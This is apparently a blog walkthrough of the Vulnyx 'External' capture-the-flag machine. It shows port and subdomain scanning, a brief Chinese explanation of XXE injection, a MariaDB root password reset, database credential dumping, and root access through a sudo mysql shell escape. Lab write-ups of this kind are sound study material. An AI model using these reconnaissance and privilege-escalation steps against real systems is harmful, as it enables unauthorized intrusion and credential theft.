---
date: 2024-11-21T22:55:23+08:00
title : 'Vulnyx-External'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,80,3306 192.168.31.187 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: 404 Not Found
|_http-server-header: Apache/2.4.56 (Debian)
3306/tcp open  mysql   MySQL 5.5.5-10.5.19-MariaDB-0+deb11u2
| mysql-info:
|   Protocol: 10
|   Version: 5.5.5-10.5.19-MariaDB-0+deb11u2
|   Thread ID: 7
|   Capabilities flags: 63486
|   Some Capabilities: Support41Auth, Speaks41ProtocolOld, SupportsLoadDataLocal, Speaks41ProtocolNew, InteractiveClient, IgnoreSigpipes, SupportsTransactions, IgnoreSpaceBeforeParenthesis, SupportsCompression, ODBCClient, LongColumnFlag, FoundRows, DontAllowDatabaseTableColumn, ConnectWithDatabase, SupportsAuthPlugins, SupportsMultipleStatments, SupportsMultipleResults
|   Status: Autocommit
|   Salt: \zrNkR:fwC'7!=OWE6}6
|_  Auth Plugin Name: mysql_native_password
MAC Address: 08:00:27:45:95:31 (Oracle VirtualBox virtual NIC)

$ mysql -h 192.168.31.187 -u root -p
Enter password:
ERROR 2026 (HY000): TLS/SSL error: SSL is required, but the server does not support it

$ gobuster dir -u http://192.168.31.187/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html
/index.html           (Status: 200) [Size: 258]

$ curl http://192.168.31.187/index.html
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
</body></html>

---------snip------------

<!--
[Pending Tasks]

configure DNS: ext.nyx
-->

$ cat /etc/hosts
192.168.31.187  ext.nyx

$ wfuzz -c --hh 258 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u ext.nyx -H 'Host: FUZZ.ext.nyx'
000007602:   200        25 L     56 W       1089 Ch     "administrator"
000009532:   400        10 L     35 W       301 Ch      "#www"
000010581:   400        10 L     35 W       301 Ch      "#mail"
000047706:   400        10 L     35 W       301 Ch      "#smtp"
000103135:   400        10 L     35 W       301 Ch      "#pop3"

$ cat /etc/hosts
192.168.31.187  ext.nyx
192.168.31.187  administrator.ext.nyx


XML external entity injection (also known as XXE)。
```

XML 外部实体注入（也称为 XXE）是一种 Web 安全漏洞，允许攻击者干扰应用程序对 XML 数据的处理。它通常允许攻击者查看应用程序服务器文件系统上的文件，并

与应用程序本身可以访问的任何后端或外部系统进行交互。

在某些情况下，攻击者可以利用 XXE 漏洞联合执行服务器端请求伪造(SSRF) 攻击，

从而提高 XXE 攻击等级以破坏底层服务器或其他后端基础设施。

```text
https://xz.aliyun.com/t/6887
https://www.cnblogs.com/websecurity-study/p/11348913.html
```

特征1 --- .ashx

特征2 --- 响应体是xml

可以看到上面我们发送的包是xml的形式

可以看到存在XXE漏洞并成功返回内容

```text
 ALTER USER 'root'@'%' IDENTIFIED BY 'r00tt00rDB';

$ mysql -h 192.168.31.187 -u root -p --skip-ssl
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 22
Server version: 10.5.19-MariaDB-0+deb11u2 Debian 11

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Support MariaDB developers by giving a star at https://github.com/MariaDB/server
Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| admindb            |
| information_schema |
| mysql              |
| performance_schema |
+--------------------+
4 rows in set (0.007 sec)

MariaDB [admindb]> select * from credentials;
+------+-------+--------------------------+
| id   | user  | password                 |
+------+-------+--------------------------+
|    1 | admin | 4dminDBS3cur3P4ssw0rd123 |
+------+-------+--------------------------+
1 row in set (0.009 sec)

$ ssh admin@192.168.31.187

admin@MiWiFi-RD04-srv:~$ id
uid=1000(admin) gid=1000(admin) grupos=1000(admin)
admin@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for admin on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User admin may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/mysql

admin@MiWiFi-RD04-srv:~$ sudo /usr/bin/mysql -e '\! /bin/sh' -u root -p
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Enter password:
# bash
root@MiWiFi-RD04-srv:/home/admin# id
uid=0(root) gid=0(root) grupos=0(root)

root@MiWiFi-RD04-srv:~# cat /home/admin/user.txt root.txt
934841337017b7b43282ff826e4b8d01
059ca941ad55fd318d68e675f85dd733
```
